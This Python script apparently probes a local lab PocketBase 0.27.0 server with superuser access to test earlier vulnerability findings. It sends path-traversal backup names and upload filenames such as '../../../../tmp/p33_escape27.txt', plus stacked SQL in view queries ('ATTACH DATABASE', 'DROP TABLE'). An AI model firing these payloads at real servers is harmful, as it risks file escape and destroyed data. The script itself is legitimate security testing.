#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""PB 0.27.0 lab (127.0.0.1:8091) falsification of PHASE33B-05 conclusions (which used 0.35.0).

Checks: superuser -> file write / exec surface in the LOWER bound of the claimed target range [0.27.0,0.36.0).
Run on VPS after starting: pocketbase serve --http=127.0.0.1:8091 --dir=/root/pb_lab27/pb_data
"""
import json, os, sys, uuid, urllib.request, urllib.error, zipfile, glob

BASE = "http://127.0.0.1:8091"
EMAIL = "lab27@pb.local"
PASS = "LabPass12345"
TOK = ""
OUT = []


def req(method, path, body=None, headers=None, raw=False, ctype="application/json"):
    url = BASE + path
    data = None
    h = {"Accept": "application/json"}
    if headers:
        h.update(headers)
    if body is not None:
        if raw:
            data = body
            h["Content-Type"] = ctype
        else:
            data = json.dumps(body).encode()
            h["Content-Type"] = "application/json"
    if TOK and "Authorization" not in h:
        h["Authorization"] = TOK
    r = urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            b = resp.read()
            return resp.status, b
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def log(name, status, body, note=""):
    txt = body[:160].decode("utf-8", "replace") if isinstance(body, (bytes, bytearray)) else str(body)[:160]
    line = "%-28s [%s] %s %s" % (name, status, txt.replace("\n", " "), note)
    print(line)
    OUT.append(line)


def main():
    global TOK
    st, b = req("POST", "/api/collections/_superusers/auth-with-password", {"identity": EMAIL, "password": PASS})
    TOK = json.loads(b).get("token", "")
    log("auth", st, b"tok_len=%d" % len(TOK))

    # A auth-refresh
    st, b = req("POST", "/api/collections/_superusers/auth-refresh", {})
    log("A_auth_refresh", st, b)

    # B settings write + restore
    st, b = req("PATCH", "/api/settings", {"meta": {"appName": "p33probe27"}})
    log("B_settings_patch", st, b)
    st, b = req("GET", "/api/settings")
    cur = json.loads(b).get("meta", {}).get("appName") if st == 200 else "?"
    log("B_settings_readback", st, ("appName=%s" % cur).encode())
    req("PATCH", "/api/settings", {"meta": {"appName": "p33restore"}})

    # C backups
    st, b = req("POST", "/api/backups", {"name": "p33lab27.zip"})
    log("C1_backup_create", st, b)
    for nm in ["../p33trav", "../../tmp/p33trav", "a/b", "p33lab27.zip" + "x" * 160]:
        st, b = req("POST", "/api/backups", {"name": nm})
        log("C2_name_%s" % (nm[:14].replace("/", "_")), st, b)
    st, b = req("GET", "/api/backups/p33lab27.zip")
    log("C4_backup_download", st, b, "len=%d" % len(b))
    st, b = req("POST", "/api/backups/p33lab27.zip/restore", {})
    log("C5_backup_restore", st, b)
    zpath = "/root/pb_lab27/pb_data/backups/p33lab27.zip"
    if os.path.exists(zpath):
        try:
            z = zipfile.ZipFile(zpath)
            names = z.namelist()
            log("C6_zip_members", 200, json.dumps(names).encode())
        except Exception as e:
            log("C6_zip_members", 0, str(e).encode())
    else:
        log("C6_zip_members", 0, b"zip missing")

    # D file upload traversal
    st, b = req("POST", "/api/collections", {"name": "p33_files", "type": "base", "fields": [{"name": "f", "type": "file"}]})
    log("D0_create_collection", st, b)
    boundary = "----p33" + uuid.uuid4().hex
    fn = "../../../../tmp/p33_escape27.txt"
    parts = []
    parts.append(("--%s\r\nContent-Disposition: form-data; name=\"f\"; filename=\"%s\"\r\nContent-Type: text/plain\r\n\r\np33probe27\r\n" % (boundary, fn)).encode())
    parts.append(("--%s--\r\n" % boundary).encode())
    body = b"".join(parts)
    st, b = req("POST", "/api/collections/p33_files/records", body, raw=True, ctype="multipart/form-data; boundary=" + boundary)
    log("D2_upload_traversal", st, b)
    log("D4_tmp_escape_exists", 200 if glob.glob("/tmp/p33_escape27*") else 404, b"tmp_hits=%d" % len(glob.glob("/tmp/p33_escape27*")))
    # find where the stored file landed
    st2, b2 = req("GET", "/api/collections/p33_files/records")
    log("D5_records_list", st2, b2[:160])
    st, b = req("DELETE", "/api/collections/p33_files")
    log("D6_del_collection", st, b)

    # E view collection SQL
    for q in ["SELECT 1 AS x; ATTACH DATABASE '/tmp/p33_attach27.db' AS p33",
              "SELECT 1 AS x; DROP TABLE p33_files",
              "SELECT name FROM sqlite_master"]:
        st, b = req("POST", "/api/collections", {"name": "p33_view_" + uuid.uuid4().hex[:6], "type": "view", "viewQuery": q, "fields": [{"name": "x", "type": "json"}]})
        log("E_view_%s" % q.split(";")[0][:18].replace(" ", "_"), st, b)
    log("E_attach_exists", 200 if os.path.exists("/tmp/p33_attach27.db") else 404, b"attach_db=%s" % os.path.exists("/tmp/p33_attach27.db"))

    print("DONE")
    with open("/tmp/pb027_range_lab_out.txt", "w", encoding="utf-8") as f:
        f.write("\n".join(OUT) + "\n")


if __name__ == "__main__":
    main()
